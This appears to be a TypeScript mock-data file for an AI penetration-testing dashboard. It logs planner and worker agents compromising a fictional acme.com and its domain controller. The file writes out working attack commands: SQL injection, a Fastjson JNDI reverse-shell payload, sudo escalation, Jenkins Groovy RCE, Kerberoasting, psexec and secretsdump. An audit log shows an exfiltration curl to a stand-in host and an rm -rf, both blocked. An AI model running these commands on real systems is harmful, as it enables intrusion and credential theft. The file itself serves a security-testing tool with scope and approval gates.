  [1201, "planner", "2026-11-13T20:25:18Z", "thinking", "i7 returned fa4 (www-data@dmz-web01), fa5 escalated to root, fa6 confirmed second NIC on 10.10.10.0/24. Verify fa6 then prove_goal(g3)."],
  [1202, "planner", "2026-11-13T20:25:30Z", "tool_use", "node_detail(fa6) — confirming dual NICs and internal reachability", undefined, "node_detail", "p2-nd"],
  [1203, "planner", "2026-11-13T20:25:38Z", "tool_result", "fa6 evidence: eth0 10.0.20.15 / eth1 10.10.10.15; ping 10.10.10.10 succeeds", undefined, "node_detail", "p2-nd"],
  [1204, "planner", "2026-11-13T20:25:50Z", "tool_use", "prove_goal(g3, evidence=fa6)", undefined, "prove_goal", "p2-pg", "DMZ foothold + root + internal reachability satisfied."],
  [1205, "planner", "2026-11-13T20:25:52Z", "tool_result", "goal g3 → met (evidence fa6 linked); g1/g2/g4 still unmet", undefined, "prove_goal", "p2-pg"],
  [1206, "planner", "2026-11-13T20:26:10Z", "tool_use", "add_intent × 4 (expand internal lateral movement with the foothold as pivot)", undefined, "add_intent", "p2-ai", "intents=[i9 host discovery, i10 cred spray, i11 Jenkins RCE, i12 Kerberoast]"],
  [1207, "planner", "2026-11-13T20:26:12Z", "tool_result", "4 intents created → ids=[i9, i10, i11, i12]", undefined, "add_intent", "p2-ai"],
  [1208, "planner", "2026-11-13T20:26:20Z", "text", "g3 met; registered g4 'Take internal domain controller DC01', dispatching i9 + parallel lateral tracks i10/i11/i12."],
  [1300, "planner", "2026-11-14T00:25:00Z", "round", "Round 3 · Target-met retrospective"],
  [1301, "planner", "2026-11-14T00:25:16Z", "thinking", "i9→fa7 (DC01/FS01/JENKINS); i11→fa8/fa9 (svc_deploy); i12→fa10 (svc_sql); i13 took DC01 via psexec/secretsdump. Verify finding before prove_goal(g4)."],
  [1302, "planner", "2026-11-14T00:25:30Z", "tool_use", "list_findings — verifying the confirmed evidence of DC01's fall", undefined, "list_findings", "p3-lf"],
  [1303, "planner", "2026-11-14T00:25:40Z", "tool_result", "F-09 'Full control of domain controller DC01 / secretsdump exported all domain hashes' critical", undefined, "list_findings", "p3-lf"],
  [1304, "planner", "2026-11-14T00:25:52Z", "tool_use", "prove_goal(g4, evidence=F-09)", undefined, "prove_goal", "p3-pg", "F-09 confirmed; g4 met."],
  [1305, "planner", "2026-11-14T00:25:54Z", "tool_result", "goal g4 → met; g2 is still open, task continues", undefined, "prove_goal", "p3-pg"],
  [1306, "planner", "2026-11-14T00:26:10Z", "text", "g4 wrapped up; i3 and i5 already cover g2 and are running. 0 new intents this round."],
  [1400, "planner", "2026-11-14T03:55:00Z", "round", "Round 4 · Admin goal met, converging on g2"],
  [1401, "planner", "2026-11-14T03:55:14Z", "thinking", "work#2 broke into admin console (i2 done) → prove_goal(g1). g2 still lacks bulk user records; raise i3/i5 priority to 9."],
  [1402, "planner", "2026-11-14T03:55:26Z", "tool_use", "prove_goal(g1, evidence=fa1)", undefined, "prove_goal", "p4-pg", "Admin access obtained; g1 met."],
  [1403, "planner", "2026-11-14T03:55:28Z", "tool_result", "goal g1 → met; remaining unmet: g2", undefined, "prove_goal", "p4-pg"],
  [1404, "planner", "2026-11-14T03:55:40Z", "thinking", "g2 requires actual bulk user data export; refine i3/i5 descriptions and raise priorities."],
  [1405, "planner", "2026-11-14T03:55:52Z", "tool_use", "add_intent × 2 (converge on g2 data retrieval, raise priority)", undefined, "add_intent", "p4-ai", "intents=[i3 admin bulk export, i5 order IDOR PII] priority=9"],
  [1406, "planner", "2026-11-14T03:55:54Z", "tool_result", "2 intents updated → ids=[i3, i5] (priority raised to 9)", undefined, "add_intent", "p4-ai"],
  [1407, "planner", "2026-11-14T03:55:58Z", "text", "g1 met (3 of 4 met: g1/g3/g4). Waiting for i3/i5 bulk retrieval results to close g2."],
  // Workers i1..i13
  [10, "work#1", "2026-11-12T09:20:00Z", "thinking", "Passively recon subdomains, then identify ports/services on alive hosts.", "i1"],
  [11, "work#1", "2026-11-12T09:20:30Z", "tool_use", "subfinder -d acme.com -silent | httpx -silent -sc -title", "i1", "bash", "t11"],
  [12, "work#1", "2026-11-12T09:22:10Z", "tool_result", "www.acme.com [200] Acme Corp\nadmin.acme.com [200] Acme Admin Login\napi.acme.com [401]\nshop.acme.com [200]\nvpn.acme.com [200]", "i1", "bash", "t11", "5 alive subdomains; admin is the admin login page."],
  [13, "work#1", "2026-11-12T09:23:00Z", "tool_use", "nmap -sV -T4 -p- 203.0.113.10", "i1", "bash", "t12"],
  [14, "work#1", "2026-11-12T09:26:40Z", "tool_result", "22/tcp ssh OpenSSH 8.9p1\n80/tcp http nginx 1.24.0\n443/tcp https nginx 1.24.0", "i1", "bash", "t12", "Ports 22/80/443 open."],
  [15, "work#1", "2026-11-12T09:27:00Z", "tool_use", "upsert_asset × 6 (subdomains + services)", "i1", "upsert_asset", "t13"],
  [16, "work#1", "2026-11-12T09:27:01Z", "tool_result", "6 assets upserted", "i1", "upsert_asset", "t13"],
  [17, "work#1", "2026-11-12T09:40:00Z", "result", "Asset reconnaissance complete; admin.acme.com handed back to the graph.", "i1", undefined, undefined, undefined, tok(96000, 6100, 61000, 9000)],
  [20, "work#2", "2026-11-14T03:31:00Z", "thinking", "Element-UI login has no captcha or rate limit; try default credentials first.", "i2"],
  [21, "work#2", "2026-11-14T03:32:00Z", "tool_use", "curl -s -d 'username=admin&password=admin' https://admin.acme.com/login -o /dev/null -w '%{http_code}'", "i2", "bash", "t21"],
  [22, "work#2", "2026-11-14T03:32:03Z", "tool_result", "401", "i2", "bash", "t21", "admin/admin failed."],
  [23, "work#2", "2026-11-14T03:32:30Z", "tool_use", "curl -si -d 'username=admin&password=admin123' https://admin.acme.com/login", "i2", "bash", "t22"],
  [24, "work#2", "2026-11-14T03:32:33Z", "tool_result", "HTTP/1.1 302 Found\nSet-Cookie: session=eyJ…; HttpOnly\nLocation: /dashboard", "i2", "bash", "t22", "admin/admin123 logged in; session cookie obtained."],
  [25, "work#2", "2026-11-14T03:33:10Z", "tool_use", "curl -s -b 'session=eyJ…' https://admin.acme.com/dashboard | grep -o '<title>[^<]*'", "i2", "bash", "t23"],
  [26, "work#2", "2026-11-14T03:33:12Z", "tool_result", "<title>Acme Admin · Console", "i2", "bash", "t23", "Confirmed inside the admin console."],
  [27, "work#2", "2026-11-14T03:34:00Z", "tool_use", "report_finding(Default Credentials, high)", "i2", "report_finding", "t24"],
  [28, "work#2", "2026-11-14T03:34:01Z", "tool_result", "finding f-6 recorded and linked to goal g1 (proves)", "i2", "report_finding", "t24"],
  [29, "work#2", "2026-11-14T03:50:00Z", "result", "Admin default credentials confirmed; goal (1) met.", "i2", undefined, undefined, undefined, tok(72000, 4800, 48000, 7200)],
  [40, "work#4", "2026-11-13T22:01:00Z", "thinking", "search?q= concatenates q into the title; test single quote for SQL error.", "i4"],
  [41, "work#4", "2026-11-13T22:02:00Z", "tool_use", "curl -s \"https://www.acme.com/search?q=1'\" | grep -i 'sql\\|syntax'", "i4", "bash", "t41"],
  [42, "work#4", "2026-11-13T22:02:04Z", "tool_result", "Unclosed quotation mark ... near '1'.", "i4", "bash", "t41", "Signs of MSSQL error-based injection."],
  [43, "work#4", "2026-11-13T22:03:00Z", "tool_use", "sqlmap -u 'https://www.acme.com/search?q=1' --batch --dbs --level 2", "i4", "bash", "t42"],
  [44, "work#4", "2026-11-14T01:18:00Z", "tool_result", "Parameter: q (GET) — error-based, MSSQL\navailable databases [4]: acme_prod, information_schema, master, tempdb", "i4", "bash", "t42", "Injection confirmed; 4 databases enumerated."],
  [45, "work#4", "2026-11-14T01:19:00Z", "tool_use", "report_finding(SQL Injection, high)", "i4", "report_finding", "t43"],
  [46, "work#4", "2026-11-14T01:19:01Z", "tool_result", "finding f-1 recorded", "i4", "report_finding", "t43"],
  [47, "work#4", "2026-11-14T01:20:00Z", "result", "SQL injection confirmed.", "i4", undefined, undefined, undefined, tok(118000, 7400, 82000, 11000)],
  [50, "work#5", "2026-11-14T02:31:00Z", "thinking", "/v1/orders?id= is numeric; fetch own order then test another user's id.", "i5"],
  [51, "work#5", "2026-11-14T02:40:00Z", "tool_use", "curl -s -H 'Authorization: Bearer <self>' https://api.acme.com/v1/orders?id=1001", "i5", "bash", "t51"],
  [52, "work#5", "2026-11-14T02:40:02Z", "tool_result", '{ "order_id":1001, "user_id":42, "amount":299 }', "i5", "bash", "t51", "Own order baseline."],
  [53, "work#5", "2026-11-14T02:43:00Z", "tool_use", "curl -s -H 'Authorization: Bearer <self>' https://api.acme.com/v1/orders?id=1002", "i5", "bash", "t52"],
  [54, "work#5", "2026-11-14T02:43:02Z", "tool_result", '{ "order_id":1002, "user_id":77, "amount":1299, "phone":"138****6021", "address":"Chaoyang, Beijing ****" }', "i5", "bash", "t52", "Unauthorized read of another user's order."],
  [55, "work#5", "2026-11-14T02:44:00Z", "tool_use", "report_finding(IDOR, high)", "i5", "report_finding", "t53"],
  [56, "work#5", "2026-11-14T02:44:01Z", "tool_result", "finding f-2 recorded", "i5", "report_finding", "t53"],
  [57, "work#5", "2026-11-14T03:58:10Z", "thinking", "Sizing unauthorized data exposure without triggering exfiltration rules.", "i5"],
  [60, "work#3", "2026-11-14T03:56:00Z", "thinking", "Enumerate admin APIs to find bulk user data export entry (goal 2).", "i3"],
  [61, "work#3", "2026-11-14T03:57:00Z", "tool_use", "curl -s -b 'session=eyJ…' https://admin.acme.com/api/users?page=1", "i3", "bash", "t61"],
  [62, "work#3", "2026-11-14T03:57:02Z", "tool_result", '{ "total": 12840, "items": [ { "id":1, "email":"a***@acme.com", "phone":"139****" } ] }', "i3", "bash", "t61", "Returns all ~12.8k users with pagination."],
  [63, "work#3", "2026-11-14T03:58:20Z", "thinking", "Bulk export hit interception rules; awaiting operator approval.", "i3"],
  [310, "workG", "2026-11-13T20:26:00Z", "thinking", "robots.txt mentions /.git; check if downloadable for white-box credentials.", "ig"],
  [311, "workG", "2026-11-13T20:27:00Z", "tool_use", "curl -s -o /dev/null -w '%{http_code}' https://www.acme.com/.git/HEAD", "ig", "bash", "tg1"],
  [312, "workG", "2026-11-13T20:27:02Z", "tool_result", "200", "ig", "bash", "tg1", ".git directory is accessible."],
  [313, "workG", "2026-11-13T20:28:00Z", "tool_use", "git-dumper https://www.acme.com/.git/ /tmp/acme && git -C /tmp/acme log --oneline | head", "ig", "bash", "tg2"],
  [314, "workG", "2026-11-13T20:30:00Z", "tool_result", "214 files recovered; HEAD=main. config.php / db.php are among them.", "ig", "bash", "tg2", "Full backend source recovered."],
  [315, "workG", "2026-11-13T20:34:00Z", "tool_use", "grep -rniE 'password|pwd|secret|Data Source' /tmp/acme/config.php", "ig", "bash", "tg3"],
  [316, "workG", "2026-11-13T20:34:03Z", "tool_result", "$db_user='sa'; $db_pass='Acme@2021'; $db_host='10.10.10.30';", "ig", "bash", "tg3", "Hardcoded internal DB credentials."],
  [317, "workG", "2026-11-13T20:36:00Z", "result", "Source leak + hardcoded DB credentials confirmed.", "ig", undefined, undefined, undefined, tok(88000, 5200, 60000, 8000)],
  [320, "work#6", "2026-11-13T14:22:00Z", "thinking", "Fingerprint shop.acme.com frameworks for known deserialization issues.", "i6"],
  [321, "work#6", "2026-11-13T14:24:00Z", "tool_use", "curl -si https://shop.acme.com/ | grep -iE 'x-powered-by|server|jsessionid'", "i6", "bash", "t6a"],
  [322, "work#6", "2026-11-13T14:24:03Z", "tool_result", "X-Powered-By: Servlet\nSet-Cookie: JSESSIONID=...", "i6", "bash", "t6a", "Java stack with /api/import JSON endpoint."],
  [323, "work#6", "2026-11-13T14:30:00Z", "tool_use", 'curl -s -H \'Content-Type: application/json\' -d \'{"a":{"@type":"java.lang.AutoCloseable"}}\' https://shop.acme.com/api/import', "i6", "bash", "t6b"],
  [324, "work#6", "2026-11-13T14:31:00Z", "tool_result", "The error stack contains com.alibaba.fastjson.JSONException (1.2.24)", "i6", "bash", "t6b", "Fastjson 1.2.24 confirmed."],
  [325, "work#6", "2026-11-13T14:40:00Z", "result", "Fingerprint matched Fastjson 1.2.24; handed to exploitation intent.", "i6", undefined, undefined, undefined, tok(64000, 4100, 42000, 6000)],
  [330, "work#7", "2026-11-13T15:12:00Z", "thinking", "Stand up rogue JNDI/LDAP service to land reverse shell via shop Fastjson RCE.", "i7"],
  [331, "work#7", "2026-11-13T15:15:00Z", "tool_use", "java -jar JNDIExploit.jar -i <vps> -l 1389 &", "i7", "bash", "t7a"],
  [332, "work#7", "2026-11-13T15:16:00Z", "tool_result", "LDAP Server started on 1389, HTTP on 8180", "i7", "bash", "t7a", "Rogue service ready."],
  [333, "work#7", "2026-11-13T15:20:00Z", "tool_use", 'curl -s -H \'Content-Type: application/json\' -d \'{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://<vps>:1389/Basic/ReverseShell/<vps>/4444","autoCommit":true}\' https://shop.acme.com/api/import', "i7", "bash", "t7b"],
  [334, "work#7", "2026-11-13T15:21:00Z", "tool_result", "LDAP received the request → ReverseShell loaded → nc listener connected", "i7", "bash", "t7b", "Payload triggered."],
  [335, "work#7", "2026-11-13T15:24:00Z", "tool_use", "id; hostname -I", "i7", "bash", "t7c"],
  [336, "work#7", "2026-11-13T15:24:02Z", "tool_result", "uid=33(www-data) gid=33 groups=33\n10.0.20.15 10.10.10.15", "i7", "bash", "t7c", "DMZ host with dual NIC to 10.10.10.x."],
  [337, "work#7", "2026-11-13T15:30:00Z", "tool_use", "report_finding(Deserialization RCE, high)", "i7", "report_finding", "t7d"],
  [338, "work#7", "2026-11-13T15:40:00Z", "result", "Deserialization RCE obtained www-data reverse shell; DMZ foothold established.", "i7", undefined, undefined, undefined, tok(132000, 8600, 90000, 12000)],
  [340, "work#8", "2026-11-13T16:02:00Z", "thinking", "Gather local sudo/SUID info for escalation to root.", "i8"],
  [341, "work#8", "2026-11-13T16:05:00Z", "tool_use", "sudo -n -l 2>/dev/null; find / -perm -4000 -type f 2>/dev/null | head", "i8", "bash", "t8a"],
  [342, "work#8", "2026-11-13T16:05:03Z", "tool_result", "User www-data may run: (ALL) NOPASSWD: /usr/bin/python3", "i8", "bash", "t8a", "Passwordless python3 sudo."],
  [343, "work#8", "2026-11-13T16:10:00Z", "tool_use", "sudo python3 -c 'import os;os.setuid(0);os.system(\"id\")'", "i8", "bash", "t8b"],
  [344, "work#8", "2026-11-13T16:10:02Z", "tool_result", "uid=0(root) gid=0(root) groups=0(root)", "i8", "bash", "t8b", "Escalated to root."],
  [345, "work#8", "2026-11-13T16:14:00Z", "tool_use", "report_finding(Privilege Escalation, high)", "i8", "report_finding", "t8c"],
  [346, "work#8", "2026-11-13T16:20:00Z", "result", "Escalation to root complete; ready to pivot internally.", "i8", undefined, undefined, undefined, tok(74000, 4700, 50000, 7000)],
  [350, "work#9", "2026-11-13T20:32:00Z", "thinking", "Scan 10.10.10.0/24 via foothold for domain controller and high-value hosts.", "i9"],
  [351, "work#9", "2026-11-13T20:36:00Z", "tool_use", "./fscan -h 10.10.10.0/24 -np -nobr 2>&1 | tail -n 30", "i9", "bash", "t9a"],
  [352, "work#9", "2026-11-13T20:55:00Z", "tool_result", "DC01(10.10.10.10) 88/389/445\nFS01(10.10.10.5) 445\nJENKINS(10.10.10.20) 8080", "i9", "bash", "t9a", "Found DC01, FS01, JENKINS."],
  [353, "work#9", "2026-11-13T21:00:00Z", "result", "Internal host discovery complete; 3 high-value targets entered the graph.", "i9", undefined, undefined, undefined, tok(82000, 5100, 56000, 8000)],
  [360, "work#10", "2026-11-14T03:42:00Z", "thinking", "Password-spray sa/Acme@2021 against DC01/FS01/JENKINS.", "i10"],
  [361, "work#10", "2026-11-14T03:44:00Z", "tool_use", "crackmapexec smb 10.10.10.5 10.10.10.10 -u sa -p 'Acme@2021'", "i10", "bash", "t10a"],
  [362, "work#10", "2026-11-14T03:44:10Z", "tool_result", "FS01 [+] acme.local\\sa:Acme@2021 (Pwn3d!)\nDC01 [-] authentication failed", "i10", "bash", "t10a", "Reused on FS01 with admin privileges."],
  [363, "work#10", "2026-11-14T03:50:00Z", "thinking", "FS01 taken; enumerating shares for more credentials...", "i10"],
  [370, "work#11", "2026-11-13T21:32:00Z", "thinking", "Check whether internal Jenkins /script requires authentication.", "i11"],
  [371, "work#11", "2026-11-13T21:35:00Z", "tool_use", "curl -s http://10.10.10.20:8080/script -o /dev/null -w '%{http_code}'", "i11", "bash", "t11a"],
  [372, "work#11", "2026-11-13T21:35:02Z", "tool_result", "200", "i11", "bash", "t11a", "Script Console accessible without login."],
  [373, "work#11", "2026-11-13T21:40:00Z", "tool_use", "curl -s -d 'script=println+\"whoami\".execute().text' http://10.10.10.20:8080/scriptText", "i11", "bash", "t11b"],
  [374, "work#11", "2026-11-13T21:40:03Z", "tool_result", "nt authority\\system", "i11", "bash", "t11b", "Groovy executes as SYSTEM."],
  [375, "work#11", "2026-11-13T21:44:00Z", "tool_use", "curl -s -d 'script=...' http://10.10.10.20:8080/scriptText  # export Jenkins credentials store", "i11", "bash", "t11c"],
  [376, "work#11", "2026-11-13T21:45:00Z", "tool_result", "acme\\svc_deploy : Deploy@Acme2024\nacme\\svc_build : Build#2023!", "i11", "bash", "t11c", "Two domain service account passwords exported."],
  [377, "work#11", "2026-11-13T21:48:00Z", "tool_use", "report_finding(Unauthenticated RCE, high)", "i11", "report_finding", "t11d"],
  [378, "work#11", "2026-11-13T21:50:00Z", "result", "Unauthenticated Jenkins RCE confirmed; domain credentials exported.", "i11", undefined, undefined, undefined, tok(96000, 6200, 64000, 9500)],
  [380, "work#12", "2026-11-13T22:42:00Z", "thinking", "Request TGS for Kerberoastable accounts using svc_deploy.", "i12"],
  [381, "work#12", "2026-11-13T22:50:00Z", "tool_use", "impacket-GetUserSPNs acme.local/svc_deploy:'Deploy@Acme2024' -dc-ip 10.10.10.10 -request", "i12", "bash", "t12a"],
  [382, "work#12", "2026-11-13T22:52:00Z", "tool_result", "svc_sql  MSSQLSvc/db01.acme.local:1433  $krb5tgs$23$*svc_sql$...", "i12", "bash", "t12a", "Obtained svc_sql TGS ticket."],
  [383, "work#12", "2026-11-13T23:10:00Z", "tool_use", "hashcat -m 13100 tgs.hash rockyou.txt --force", "i12", "bash", "t12b"],
  [384, "work#12", "2026-11-13T23:18:00Z", "tool_result", "$krb5tgs$23$*svc_sql$...:Sql@2020", "i12", "bash", "t12b", "Cracked Sql@2020 in 8 minutes."],
  [385, "work#12", "2026-11-13T23:19:00Z", "tool_use", "report_finding(Kerberoasting, high)", "i12", "report_finding", "t12c"],
  [386, "work#12", "2026-11-13T23:20:00Z", "result", "Kerberoasting cracked svc_sql's password.", "i12", undefined, undefined, undefined, tok(108000, 6800, 72000, 10000)],
  [390, "work#13", "2026-11-13T23:52:00Z", "thinking", "Verify svc_deploy Domain Admins membership, then psexec DC01.", "i13"],
  [391, "work#13", "2026-11-13T23:55:00Z", "tool_use", "net rpc group members 'Domain Admins' -U 'acme.local/svc_deploy%Deploy@Acme2024' -S 10.10.10.10", "i13", "bash", "t13a"],
  [392, "work#13", "2026-11-13T23:55:05Z", "tool_result", "ACME\\Administrator\nACME\\svc_deploy", "i13", "bash", "t13a", "svc_deploy is in Domain Admins."],
  [393, "work#13", "2026-11-14T00:00:00Z", "tool_use", "impacket-psexec acme.local/svc_deploy:'Deploy@Acme2024'@10.10.10.10", "i13", "bash", "t13b"],
  [394, "work#13", "2026-11-14T00:00:10Z", "tool_result", "C:\\Windows\\system32> whoami\nnt authority\\system", "i13", "bash", "t13b", "SYSTEM on DC01."],
  [395, "work#13", "2026-11-14T00:05:00Z", "tool_use", "impacket-secretsdump acme.local/svc_deploy:'Deploy@Acme2024'@10.10.10.10 -just-dc", "i13", "bash", "t13c"],
  [396, "work#13", "2026-11-14T00:10:00Z", "tool_result", "Administrator:500:aad3b435...:::  krbtgt:502:aad3b435...:::", "i13", "bash", "t13c", "All domain NTLM hashes exported."],
  [397, "work#13", "2026-11-14T00:15:00Z", "tool_use", "report_finding(Domain Compromise, high)", "i13", "report_finding", "t13d"],
  [398, "work#13", "2026-11-14T00:20:00Z", "result", "Domain controller DC01 taken; secretsdump exported all domain hashes.", "i13", undefined, undefined, undefined, tok(144000, 9200, 96000, 14000)],
  // Mainagent
  [70, "mainagent", "2026-11-14T03:18:00Z", "user", "Where should we start on the admin console?"],
  [71, "mainagent", "2026-11-14T03:18:06Z", "text", "admin.acme.com is an Element-UI admin console with no captcha and no rate limit. Try default credentials (admin/admin123) first; high-priority intent injected."],
  [72, "mainagent", "2026-11-14T03:52:00Z", "user", "Got the admin console; what's the focus next?"],
  [73, "mainagent", "2026-11-14T03:52:08Z", "text", "Goal 2 is reading user sensitive data: advance admin user API enumeration and API IDOR in parallel. Bulk exports require approval."],
  [400, "mainagent", "2026-11-13T15:42:00Z", "user", "Got the shell; how do we proceed?"],
  [401, "mainagent", "2026-11-13T15:42:10Z", "text", "Escalate to root first (sudo -l looks promising), then pivot from the DMZ for internal discovery."],
  [402, "mainagent", "2026-11-13T21:22:00Z", "user", "Internal scan done; that Jenkins box looks unauthenticated?"],
  [403, "mainagent", "2026-11-13T21:22:08Z", "text", "Yes, /script gives unauthenticated Groovy RCE. Hint injected to hit Jenkins first and export domain credentials."],
  [404, "mainagent", "2026-11-14T00:22:00Z", "user", "DC01 taken? Give me a summary."],
  [405, "mainagent", "2026-11-14T00:22:12Z", "text", "Confirmed taken. Attack path: shop Fastjson RCE → DMZ escalation → Jenkins exported svc_deploy (Domain Admin) → psexec DC01 SYSTEM → secretsdump all hashes."],
] as ActSeed[]).map(mkAct);

export function activityForTask(): Activity[] { return activity; }

// ── Token stats ──────────────────────────────────────────────────────────────
export const tokenWorkers: TokenUsage[] = ([
  ["planner", 320000, 24000, 210000, 33000], ["work#1", 288000, 21000, 190000, 28000],
  ["work#2", 402000, 31000, 280000, 41000], ["work#3", 274500, 20320, 210400, 30000],
  ["workG", 88000, 5200, 60000, 8000], ["work#6", 64000, 4100, 42000, 6000],
  ["work#7", 132000, 8600, 90000, 12000], ["work#8", 74000, 4700, 50000, 7000],
  ["work#9", 82000, 5100, 56000, 8000], ["work#10", 46000, 3200, 30000, 4500],
  ["work#11", 96000, 6200, 64000, 9500], ["work#12", 108000, 6800, 72000, 10000],
  ["work#13", 144000, 9200, 96000, 14000],
] as const).map(([worker, i, o, cr, cw]) => ({ worker, ...tok(i, o, cr, cw) }));

export const tokenSessions: SessionTokenUsage[] = (() => {
  const totals = new Map<string, SessionTokenUsage>();
  for (const item of activity) {
    if (item.kind !== "result") continue;
    const session = item.worker === "mainagent" ? "main" : item.worker === "planner" ? "plan" : item.intent_id ? `intent:${item.intent_id}` : "";
    if (!session) continue;
    const cur = totals.get(session) ?? { session, ...tok(0, 0, 0, 0) };
    cur.input_tokens += item.input_tokens ?? 0;
    cur.output_tokens += item.output_tokens ?? 0;
    cur.cache_read_tokens += item.cache_read_tokens ?? 0;
    cur.cache_write_tokens += item.cache_write_tokens ?? 0;
    totals.set(session, cur);
  }
  return [...totals.values()];
})();

export const tokenTotal: TokenTotal = grandTotal;

export const dailyTokens: DailyTokenBucket[] = Array.from({ length: 30 }, (_, i) => {
  const d = new Date("2026-11-14T00:00:00Z");
  d.setUTCDate(d.getUTCDate() - (29 - i));
  const wave = 40000 + Math.round(30000 * Math.abs(Math.sin(i / 3)));
  return { date: d.toISOString().slice(0, 10), ...tok(wave, Math.round(wave * 0.08), Math.round(wave * 0.7), Math.round(wave * 0.12)) };
});

export const convTokens: ConvTokenSummary[] = [
  { llm_profile_id: 1, created_at: "2026-11-13T10:00:00Z", ...tok(42000, 3800, 26000, 5200) },
  { llm_profile_id: 2, created_at: "2026-11-12T16:00:00Z", ...tok(18000, 1600, 9000, 2100) },
];

// ── Traffic ──────────────────────────────────────────────────────────────────
const exchanges = [
  ["x-1", "www.acme.com", "GET", "https://www.acme.com/", 200, "text/html", 48213],
  ["x-2", "www.acme.com", "GET", "https://www.acme.com/search?q=test", 200, "text/html", 5120],
  ["x-3", "www.acme.com", "GET", "https://www.acme.com/.git/HEAD", 200, "text/plain", 23],
  ["x-4", "admin.acme.com", "GET", "https://admin.acme.com/login", 200, "text/html", 12044],
  ["x-5", "admin.acme.com", "POST", "https://admin.acme.com/login", 302, "text/html", 0],
  ["x-6", "admin.acme.com", "GET", "https://admin.acme.com/dashboard", 200, "text/html", 33120],
  ["x-7", "admin.acme.com", "GET", "https://admin.acme.com/api/users?page=1", 200, "application/json", 8842],
  ["x-8", "api.acme.com", "GET", "https://api.acme.com/v1/orders?id=1001", 200, "application/json", 640],
  ["x-9", "api.acme.com", "GET", "https://api.acme.com/v1/orders?id=1002", 200, "application/json", 655],
  ["x-10", "api.acme.com", "GET", "https://api.acme.com/v1/users/me", 200, "application/json", 312],
  ["x-11", "api.acme.com", "GET", "https://api.acme.com/v1/admin", 401, "application/json", 45],
  ["x-12", "shop.acme.com", "GET", "https://shop.acme.com/checkout", 200, "text/html", 21990],
  ["x-13", "shop.acme.com", "POST", "https://shop.acme.com/pay", 200, "application/json", 128],
  ["x-14", "www.acme.com", "GET", "https://www.acme.com/robots.txt", 200, "text/plain", 88],
  ["x-15", "shop.acme.com", "POST", "https://shop.acme.com/api/import", 500, "application/json", 2048],
  ["x-16", "shop.acme.com", "POST", "https://shop.acme.com/api/import", 200, "application/json", 0],
  ["x-17", "10.10.10.20", "GET", "http://10.10.10.20:8080/script", 200, "text/html", 14200],
  ["x-18", "10.10.10.20", "POST", "http://10.10.10.20:8080/scriptText", 200, "text/plain", 86],
  ["x-19", "10.10.10.10", "POST", "https://10.10.10.10:445/psexec", 200, "application/octet-stream", 0],
] as const;

export const traffic: TrafficResp = {
  enabled: true, proxy: ":8788", count: exchanges.length, total: exchanges.length, page: 0, size: 100,
  exchanges: exchanges.map(([id, host, method, url, status, content_type, resp_len], i) => ({
    id, host, method, url, status, content_type, resp_len,
    ts: `2026-11-14T0${1 + (i % 3)}:${String(10 + i).padStart(2, "0")}:00Z`,
  })),
};

const hostCounts: Record<string, number> = {};
for (const [, host] of exchanges) hostCounts[host] = (hostCounts[host] ?? 0) + 1;
export const trafficHosts: TrafficHost[] = Object.entries(hostCounts).map(([host, count]) => ({ host, count }));

export const trafficDetail: TrafficDetail = {
  req: "GET /v1/orders?id=1002 HTTP/1.1\nHost: api.acme.com\nAuthorization: Bearer eyJhbGciOiJIUzI1NiJ9...\nUser-Agent: ARTEX-worker/1.0\nAccept: application/json\n\n",
  resp: 'HTTP/1.1 200 OK\nContent-Type: application/json\nContent-Length: 655\n\n{\n  "order_id": 1002,\n  "user_id": 77,\n  "amount": 1299.00,\n  "address": "Chaoyang, Beijing ****",\n  "phone": "138****6021",\n  "items": [{ "sku": "A-100", "qty": 1 }]\n}',
};

// ── Audit ────────────────────────────────────────────────────────────────────
export const audit: Audit = {
  attributions: { allow: 312, block: 9 },
  entries: ([
    ["2026-11-14T03:33:00Z", "allow", "curl -s -d 'username=admin...' https://admin.acme.com/login"],
    ["2026-11-14T03:57:00Z", "allow", "curl -s -b 'session=...' https://admin.acme.com/api/users"],
    ["2026-11-14T02:10:00Z", "block", "curl https://out.evil.example/exfil", "Out of scope: out.evil.example is not in scope"],
    ["2026-11-13T22:03:00Z", "allow", "sqlmap -u 'https://www.acme.com/search?q=1' --batch"],
    ["2026-11-13T21:00:00Z", "block", "rm -rf /var/www", "Destructive command gate: rm -rf was denied"],
    ["2026-11-13T20:30:00Z", "allow", "git-dumper https://www.acme.com/.git/ /tmp/acme"],
    ["2026-11-13T15:20:00Z", "allow", "curl -s -H 'Content-Type: application/json' -d '{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\"...}' https://shop.acme.com/api/import"],
    ["2026-11-13T21:40:00Z", "allow", "curl -s -d 'script=println+\"whoami\"...' http://10.10.10.20:8080/scriptText"],
    ["2026-11-14T00:00:00Z", "allow", "impacket-psexec acme.local/svc_deploy@10.10.10.10"],
    ["2026-11-14T00:05:00Z", "block", "impacket-secretsdump acme.local/svc_deploy@10.10.10.10 -just-dc", "Data exfiltration gate: secretsdump requires manual approval"],
    ["2026-11-14T00:06:00Z", "allow", "impacket-secretsdump acme.local/svc_deploy@10.10.10.10 -just-dc  # approved and allowed"],
  ] as [string, "allow" | "block", string, string?][]).map(([ts, action, command, reason]) => ({ ts, tool: "bash", action, command, ...(reason ? { reason } : {}) })),
};

// ── LLM Profiles & Config ────────────────────────────────────────────────────
export const llmProfiles: LLMProfile[] = [
  { id: "1", name: "Claude Opus 4.8", format: "anthropic", model: "claude-opus-4-8", api_key_hint: "…a3f2", rate_per_second: 0, rate_per_minute: 0, context_window_k: 1000, thinking_type: "enabled", reasoning_effort: "high", is_default: true, priority: 0, pool_exclude: false, max_tokens: 0, max_tokens_field: "" },
  { id: "2", name: "DeepSeek V4", format: "openai", base_url: "https://api.deepseek.com", model: "deepseek-v4-flash", api_key_hint: "…9c11", rate_per_second: 0, rate_per_minute: 60, context_window_k: 128, thinking_type: "", reasoning_effort: "", is_default: false, priority: 10, pool_exclude: false, max_tokens: 8192, max_tokens_field: "max_completion_tokens" },
];

export const llmConfig = { configured: true, provider: "anthropic", model: "claude-opus-4-8", base_url: "", proxy: "", key_set: true, rate_per_second: 0, rate_per_minute: 0, context_window_k: 1000, thinking_type: "enabled", reasoning_effort: "high" };

// ── Agents ───────────────────────────────────────────────────────────────────
export const agents: Agent[] = [
  { id: "1001", key: "retester", name: "Finding retest", role: "assistant", builtin: false, enabled: true, description: "Started manually from the finding detail; saves an independent retest conclusion", max_turns: 0, mcp_count: 0, skill_count: 0, tool_count: 2 },
